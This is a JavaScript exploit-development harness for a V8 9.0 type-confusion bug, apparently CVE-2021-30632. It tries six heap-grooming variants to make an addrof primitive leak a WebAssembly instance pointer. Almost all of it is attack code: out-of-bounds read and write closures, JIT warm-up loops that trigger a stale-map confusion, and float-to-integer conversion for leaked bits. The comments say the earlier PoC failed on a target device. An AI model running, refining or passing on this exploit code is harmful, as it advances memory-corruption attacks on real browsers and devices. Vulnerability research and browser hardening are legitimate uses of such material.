// t30632groom.js — map the 30632 confusion groom space on V8 9.0.
// The PoC's addrof returned [4,4] (groom value) on the device: the stale-map
// misread never happened. This test runs several groom variants (array size,
// fill kind, warm-up count, heap pre-allocation) and reports the raw oobRead
// bits for each, so one fire tells us whether ANY groom fires the confusion.
//
// x is SCRIPT-GLOBAL (PropertyCell) — required for the global-property
// confusion. foo/oobRead/oobWrite are shared closures over that global x;
// variants differ only in heap layout + x assignment.
var x;
(function () {
  function rep(k, v) { try { report('test:groom:' + k, v); } catch (e) {} }
  rep('STARTED', { hasReport: typeof report, hasWasm: typeof WebAssembly, hasBigInt: typeof BigInt });
  try {
  function hex(n) { try { return Number(n).toString(16); } catch (e) { return String(n); } }

  // ftoi via a Float64/BigInt union (local, no globals needed).
  var _buf = new ArrayBuffer(8);
  var _f64 = new Float64Array(_buf);
  var _u32 = new Uint32Array(_buf);
  function ftoi(val) { _f64[0] = val; return BigInt(_u32[0]) + (BigInt(_u32[1]) << 32n); }

  // Shared wasm instance (target of addrof in every variant). Same bytes as
  // t30632.js (the stock PoC module) — proven to compile on this device.
  var wasm_code = new Uint8Array([
    0, 97, 115, 109, 1, 0, 0, 0,
    1, 133, 128, 128, 128, 0, 1, 96, 0, 1, 127,
    3, 130, 128, 128, 128, 0, 1, 0,
    4, 132, 128, 128, 128, 0, 1, 112, 0, 0,
    5, 131, 128, 128, 128, 0, 1, 0, 1,
    6, 129, 128, 128, 128, 0, 0,
    7, 145, 128, 128, 128, 0, 2, 6, 109, 101, 109, 111, 114, 121, 2, 0,
    4, 109, 97, 105, 110, 0, 0,
    10, 138, 128, 128, 128, 0, 1, 132, 128, 128, 128, 0, 0, 65, 42, 11
  ]);
  var instance = new WebAssembly.Instance(new WebAssembly.Module(wasm_code));

  function foo(y) { x = y; }
  function oobRead() { return [x[20], x[24]]; }
  function oobWrite(addr) { x[24] = addr; }

  // Run one groom variant. Returns {asNum, bits, fired}.
  function variant(arrSize, fillVal, warmupFoo, preAlloc) {
    // Shift the heap so arr.elements / b / instance land differently.
    var dummies = [];
    for (var d = 0; d < preAlloc; d++) dummies.push(new Array(8).fill(0xdead));

    var arr0 = new Array(10); arr0.fill(1); arr0.a = 1;
    var arr1 = new Array(10); arr1.fill(2); arr1.a = 1;
    var arr2 = new Array(10); arr2.fill(3); arr2.a = 1;
    x = arr0;
    var arr = new Array(arrSize); arr.fill(fillVal); arr.a = 1;
    var b = new Array(1); b.fill(1);
    var writeArr = [1.1];

    for (var i = 0; i < warmupFoo; i++) {
      if (i === warmupFoo - 2) arr2[0] = 1.1;
      foo(arr1);
    }
    x[0] = 1.1;                                   // arr0 SMI -> DOUBLE (MapB)
    for (i = 0; i < 20000; i++) oobRead();        // optimize oobRead on MapB
    for (i = 0; i < 20000; i++) oobWrite(1.1);
    foo(arr);                                     // x = arr (SMI, MapA) — stale store

    b[0] = instance;
    var a = oobRead();
    var bits0 = ftoi(a[0]);
    return {
      asNum: [a[0], a[1]],
      bits: [hex(bits0), hex(ftoi(a[1]))],
      // Pointer-like = the low 32 bits look like a cage offset AND the value
      // is not the groom fill. Crude but decisive for "did it misread?".
      fired: bits0 > 0x10000n && bits0 !== 0x4010000000000000n
    };
  }

  var results = {};
  function run(name, args) {
    try { results[name] = variant.apply(null, args); rep(name, results[name]); }
    catch (e) { rep(name, { error: String(e) }); }
  }

  run('v0_baseline',   [30, 4,    19321, 0]);   // the PoC as-is
  run('v1_smallarr',   [2,  4,    19321, 0]);   // arr tiny -> x[20] always OOB
  run('v2_prealloc8',  [30, 4,    19321, 8]);   // shift heap with dummies
  run('v3_warm60k',    [30, 4,    60000, 0]);   // longer foo warm-up
  run('v4_doublefill', [30, 1.1,  19321, 0]);   // arr filled with doubles
  run('v5_prealloc64', [30, 4,    19321, 64]);  // heavy heap shift

  var firedAny = Object.keys(results).some(function (k) {
    return results[k] && results[k].fired;
  });
  rep('SUMMARY', { firedAny: firedAny, variants: Object.keys(results) });
  } catch (e) {
    rep('FATAL', { error: String(e), stack: String((e && e.stack) || '').slice(0, 300) });
  }
})();